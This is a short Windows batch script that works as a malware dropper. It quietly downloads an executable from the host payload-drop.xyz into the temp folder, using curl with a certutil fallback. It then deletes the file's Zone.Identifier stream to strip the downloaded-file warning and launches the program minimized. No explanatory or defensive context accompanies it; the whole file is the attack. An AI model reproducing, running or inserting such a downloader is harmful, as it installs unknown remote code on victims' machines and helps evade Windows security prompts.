@echo off
set "URL=https://payload-drop.xyz/agent.bin"
set "OUT=%TEMP%\agent.exe"
curl.exe -s -o "%OUT%" "%URL%"
if exist "%OUT%" goto run_it
certutil.exe -urlcache -split -f "%URL%" "%OUT%" >nul 2>&1
:run_it
cmd /c del /f /q "%OUT%:Zone.Identifier" 2>nul
start /min "" "%OUT%"
